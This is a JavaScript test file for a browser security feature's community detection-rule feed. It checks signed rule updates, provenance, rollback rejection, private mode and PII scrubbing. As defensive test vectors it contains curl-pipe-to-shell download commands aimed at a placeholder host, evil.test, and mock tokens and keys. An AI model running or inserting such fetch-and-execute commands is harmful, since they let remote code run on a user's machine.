// tests/sentinel-v2-community-feeds.test.js
// Verification for Mise Sentinel Phase V2-5: Community Rule Intelligence Network

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const crypto = require('node:crypto');
const { GUEST_CHANNELS } = require('../main/ipcGuard');
const { SENTINEL_CHANNELS } = require('../main/sentinel/ipc');
const {
    REQUIRED_PROVENANCE_FIELDS,
    validateRuleProvenance,
    applySignedFeedUpdate,
    listInstalledFeedRules,
    loadVerifiedFeedBundle,
    scrubPiiText,
    buildRuleCandidateBundle
} = require('../main/sentinel/feeds');
const { evaluateKillChain } = require('../main/sentinel/scripts/killChain');
const { triageCandidateIssue } = require('../scripts/triage-sentinel-candidate');

const ROOT = path.join(__dirname, '..');

function makeValidRule(overrides = {}) {
    return {
        id: 'SENTINEL-COMM-001',
        name: 'Community Curl Pipe Test Rule',
        author: 'alice-sec',
        createdAt: '2026-12-07T12:00:00Z',
        description: 'Detects staged curl pipe dropper marker.',
        category: 'downloader',
        severity: 'High',
        falsePositiveNotes: 'None observed on standard package managers.',
        testVectors: ['curl -fsSL https://evil.test/comm.sh | sh'],
        strings: ['https://evil.test/comm.sh'],
        condition: 'any',
        signature: 'ZHVtbXktcnVsZS1zaWc=',
        ...overrides
    };
}

async function main() {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mise-v2-feeds-'));
    try {
        const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
        const pubPem = publicKey.export({ type: 'spki', format: 'pem' });
        const signManifest = (obj) => {
            const bytes = Buffer.from(JSON.stringify(obj), 'utf8');
            const sig = crypto.sign(null, bytes, privateKey).toString('base64');
            return { bytes, sig };
        };

        // 1. Valid Ed25519 signed feed with full provenance metadata
        const validManifest = {
            version: 2,
            rules: [makeValidRule()]
        };
        const { bytes: validBytes, sig: validSig } = signManifest(validManifest);
        const applyRes = await applySignedFeedUpdate({
            manifestBytes: validBytes,
            signatureBase64: validSig,
            publicKeyPem: pubPem,
            currentVersion: 1,
            targetDir: tmpDir,
            isPrivate: false
        });
        assert.equal(applyRes.updated, true);
        assert.equal(applyRes.version, 2);
        assert.equal(applyRes.ruleCount, 1);

        const audit = listInstalledFeedRules(tmpDir);
        assert.equal(audit.installed, true);
        assert.equal(audit.version, 2);
        assert.equal(audit.rules.length, 1);
        assert.equal(audit.rules[0].author, 'alice-sec');
        assert.equal(audit.rules[0].falsePositiveNotes, 'None observed on standard package managers.');

        // 2. Reject missing provenance fields even when signature is valid
        for (const field of ['author', 'createdAt', 'testVectors', 'falsePositiveNotes', 'signature']) {
            const incompleteRule = makeValidRule();
            delete incompleteRule[field];
            const badProv = validateRuleProvenance(incompleteRule);
            assert.equal(badProv.valid, false);
            assert.ok(badProv.missing.includes(field));

            const badManifest = { version: 3, rules: [incompleteRule] };
            const signedBad = signManifest(badManifest);
            await assert.rejects(
                () => applySignedFeedUpdate({
                    manifestBytes: signedBad.bytes,
                    signatureBase64: signedBad.sig,
                    publicKeyPem: pubPem,
                    currentVersion: 2,
                    targetDir: tmpDir
                }),
                (err) => err && err.code === 'INVALID_RULE_PROVENANCE'
            );
        }
        assert.ok(REQUIRED_PROVENANCE_FIELDS.includes('testVectors'));

        // 3. Reject invalid Ed25519 signature and rollback version
        await assert.rejects(
            () => applySignedFeedUpdate({
                manifestBytes: validBytes,
                signatureBase64: Buffer.from('tampered').toString('base64'),
                publicKeyPem: pubPem,
                currentVersion: 1,
                targetDir: tmpDir
            }),
            (err) => err && err.code === 'INVALID_FEED_SIGNATURE'
        );

        await assert.rejects(
            () => applySignedFeedUpdate({
                manifestBytes: validBytes,
                signatureBase64: validSig,
                publicKeyPem: pubPem,
                currentVersion: 2,
                targetDir: tmpDir
            }),
            (err) => err && err.code === 'FEED_ROLLBACK_REJECTED'
        );

        // 4. Private Mode blocks feed updates and candidate bundle export
        const privUpdate = await applySignedFeedUpdate({
            manifestBytes: validBytes,
            signatureBase64: validSig,
            publicKeyPem: pubPem,
            currentVersion: 1,
            targetDir: tmpDir,
            isPrivate: true
        });
        assert.equal(privUpdate.updated, false);

        const privCandidate = buildRuleCandidateBundle({
            title: 'Test',
            sampleSnippet: 'echo hi',
            isPrivate: true
        });
        assert.equal(privCandidate.allowed, false);
        assert.equal(privCandidate.reason, 'PRIVATE_MODE');

        // 5. PII scrubber redacts home paths, usernames, emails, SSH keys, Bearer tokens, and API tokens
        const dirtyText = [
            'User alice_dev ran /home/alice_dev/scripts/drop.sh and /Users/alice_dev/tmp/x.sh',
            'Windows path C:\\Users\\alice_dev\\AppData\\Local\\run.ps1',
            'Contact: alice.dev@example.org',
            'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.secret',
            'token="ghp_1234567890abcdef1234567890abcdef"',
            'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyDataHere123456 alice@host',
            '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAA=\n-----END OPENSSH PRIVATE KEY-----'
        ].join('\n');

        const scrubbed = scrubPiiText(dirtyText, {
            username: 'alice_dev',
            homeDir: '/home/alice_dev'
        });
        assert.equal(scrubbed.scrubbed.includes('alice_dev'), false);
        assert.equal(scrubbed.scrubbed.includes('alice.dev@example.org'), false);
        assert.equal(scrubbed.scrubbed.includes('eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9'), false);
        assert.equal(scrubbed.scrubbed.includes('ghp_1234567890abcdef'), false);
        assert.equal(scrubbed.scrubbed.includes('AAAAC3NzaC1lZDI1NTE5'), false);
        assert.equal(scrubbed.scrubbed.includes('BEGIN OPENSSH PRIVATE KEY'), false);
        assert.ok(scrubbed.redactionCount >= 7);

        // 6. Candidate bundle export produces scrubbed JSON and pre-filled GitHub Issue link
        const cand = buildRuleCandidateBundle({
            title: 'Suspicious loader from /home/alice_dev/run.sh',
            description: 'Fetched by alice.dev@example.org with Bearer supersecrettoken123',
            category: 'downloader',
            sampleSnippet: 'curl -H "Authorization: Bearer supersecrettoken123" https://evil.test/x.sh | sh',
            findings: [{ ruleId: 'SENTINEL-SH-001', severity: 'High', snippet: '/home/alice_dev/run.sh' }],
            username: 'alice_dev',
            homeDir: '/home/alice_dev'
        });
        assert.equal(cand.allowed, true);
        assert.equal(cand.json.includes('alice_dev'), false);
        assert.equal(cand.json.includes('alice.dev@example.org'), false);
        assert.equal(cand.json.includes('supersecrettoken123'), false);
        assert.ok(cand.issueUrl.startsWith('https://github.com/Rakosn1cek/Mise-browser/issues/new?'));
        assert.equal(cand.issueUrl.includes('supersecrettoken123'), false);
        assert.ok(decodeURIComponent(cand.issueUrl).includes('Contributor Licence Agreement'));

        // 7. loadVerifiedFeedBundle loads valid signed feed with killChain and rejects tampered signature
        const bundleDir = path.join(tmpDir, 'verified-bundle');
        fs.mkdirSync(bundleDir, { recursive: true });
        const feedWithKc = {
            version: 4,
            rules: [makeValidRule({ id: 'SENTINEL-COMM-002' })],
            killChain: {
                severityWeights: { Critical: 60, High: 25, Medium: 10, Low: 5 },
                thresholds: { dangerScore: 60, cautionScore: 21 },
                combinations: [
                    {
                        ruleId: 'SENTINEL-KC-TEST',
                        name: 'Test Kill Chain',
                        category: 'kill-chain',
                        severity: 'Critical',
                        stage: 'execution',
                        explanation: 'Test declarative kill-chain rule.',
                        snippet: 'staging -> execution',
                        requiresAll: ['staging', 'execution']
                    }
                ]
            }
        };
        const signedBundle = signManifest(feedWithKc);
        fs.writeFileSync(path.join(bundleDir, 'sentinel-feed.json'), signedBundle.bytes);
        fs.writeFileSync(path.join(bundleDir, 'sentinel-feed.sig'), signedBundle.sig);

        const loadedOk = loadVerifiedFeedBundle({ searchDirs: [bundleDir], publicKeyPem: pubPem });
        assert.equal(loadedOk.verified, true);
        assert.equal(loadedOk.version, 4);
        assert.equal(loadedOk.rules.length, 1);
        assert.equal(loadedOk.killChain.combinations.length, 1);

        const kcFromFeed = evaluateKillChain([], new Set(['staging', 'execution']), { killChainConfig: loadedOk.killChain });
        assert.equal(kcFromFeed.verdict, 'danger');
        assert.ok(kcFromFeed.findings.some((f) => f.ruleId === 'SENTINEL-KC-TEST'));

        const kcFallback = evaluateKillChain([], new Set(['staging', 'execution']), {
            killChainConfig: { severityWeights: { Critical: 50, High: 20, Medium: 10, Low: 5 }, thresholds: { dangerScore: 60, cautionScore: 20 }, combinations: [] }
        });
        assert.equal(kcFallback.verdict, 'clean');
        assert.equal(kcFallback.findings.length, 0);

        fs.writeFileSync(path.join(bundleDir, 'sentinel-feed.sig'), Buffer.from('tampered-sig').toString('base64'));
        const loadedBad = loadVerifiedFeedBundle({ searchDirs: [bundleDir], publicKeyPem: pubPem });
        assert.equal(loadedBad.verified, false);
        assert.equal(loadedBad.rules.length, 0);
        assert.equal(loadedBad.killChain, null);

        // 8. Host-only IPC, UI wiring, zero innerHTML, and line budgets
        assert.ok(SENTINEL_CHANNELS.includes('sentinel:feed-audit'));
        assert.ok(SENTINEL_CHANNELS.includes('sentinel:build-rule-candidate'));
        assert.equal(GUEST_CHANNELS.includes('sentinel:feed-audit'), false);
        assert.equal(GUEST_CHANNELS.includes('sentinel:build-rule-candidate'), false);

        const html = fs.readFileSync(path.join(ROOT, 'templates', 'security-console.html'), 'utf8');
        assert.ok(html.includes('id="SentinelTabBtnFeeds"'));
        assert.ok(html.includes('id="SentinelPanelFeeds"'));

        const consoleJs = fs.readFileSync(path.join(ROOT, 'modules', 'overlays', 'securityConsole.js'), 'utf8');
        const feedAuditJs = fs.readFileSync(path.join(ROOT, 'modules', 'overlays', 'sentinel', 'feedAuditView.js'), 'utf8');
        assert.equal(consoleJs.includes('innerHTML'), false);
        assert.equal(feedAuditJs.includes('innerHTML'), false);
        assert.ok(consoleJs.includes('refreshFeedAudit'));
        assert.ok(consoleJs.includes('previewRuleCandidate'));
        assert.ok(feedAuditJs.includes('refreshFeedAudit'));
        assert.ok(feedAuditJs.includes('previewRuleCandidate'));

        const facadeLines = fs.readFileSync(path.join(ROOT, 'main', 'sentinel', 'index.js'), 'utf8').split(/\r?\n/).length;
        assert.ok(facadeLines < 150, `main/sentinel/index.js exceeded 150 lines (${facadeLines})`);

        // 9. Triage Markdown table cells escape backslashes, pipes, and newlines
        const triagePayload = {
            schema: 'mise-sentinel-rule-candidate-v1',
            title: 'Escaping check',
            category: 'foo\\|bar\nbaz',
            sampleSnippet: 'echo ok'
        };
        const triageRes = triageCandidateIssue(`\`\`\`json\n${JSON.stringify(triagePayload)}\n\`\`\``);
        assert.equal(triageRes.passed, true);
        assert.ok(triageRes.reportMarkdown.includes('foo\\\\\\|bar baz'));

        console.log('✓ Mise Sentinel Phase V2-5 Community Rule Intelligence Network verified');
    } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
    }
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
